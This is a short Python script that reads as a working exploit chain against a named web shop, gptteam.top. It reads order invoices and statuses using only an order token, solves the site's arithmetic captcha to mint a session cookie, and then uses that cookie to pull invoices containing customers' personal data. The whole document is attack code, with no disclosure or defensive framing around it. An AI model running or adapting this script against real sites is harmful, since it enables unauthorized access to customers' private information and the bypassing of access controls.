#!/usr/bin/env python3
# gptteam.top: order token -> PII -> proof_code -> lookup_pass -> verify -> invoice PII
# Requires: requests; captcha SVG parsing from target (see original gpt_exploit.solve_once)
import json, re, sys, time, urllib.parse, requests

BASE = "https://gptteam.top"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"
S = requests.Session(); S.headers.update({"User-Agent": UA, "Accept": "application/json"})

def zero_cookie_read(token):
    inv = S.get(f"{BASE}/shop/orders/{urllib.parse.quote(token)}/invoice", timeout=25)
    st  = S.get(f"{BASE}/shop/orders/{urllib.parse.quote(token)}/status",  timeout=25)
    return inv.status_code, inv.json(), st.status_code, st.json()

# captcha: GET /warranty/captcha -> {"token","svg"}; svg is plain arithmetic strokes a op b = ?
# parse it (Tesseract/ddddocr/custom path parser), then:
def mint_pass(email, captcha_token, answer):
    r = S.post(f"{BASE}/warranty/check",
               json={"email": email, "code": None,
                     "captcha_token": captcha_token, "captcha_answer": str(answer)}, timeout=25)
    return r  # 200 => Set-Cookie session=<lookup_pass itsdangerous cookie>

def verify_and_invoice(order_id, proof, pass_cookie):
    r = S.post(f"{BASE}/shop/orders/verify", json={"order_id": order_id, "proof": proof},
               headers={"Cookie": pass_cookie}, timeout=25)
    ck = r.headers.get("Set-Cookie", "")
    m = re.search(r"session=([^;]+)", ck)
    sess = "session=" + m.group(1) if m else pass_cookie
    return r.status_code, r.json(), S.get(f"{BASE}/shop/invoices/{order_id}",
                                          headers={"Cookie": sess}, timeout=25).json()

if __name__ == "__main__":
    token = sys.argv[1]
    print(zero_cookie_read(token))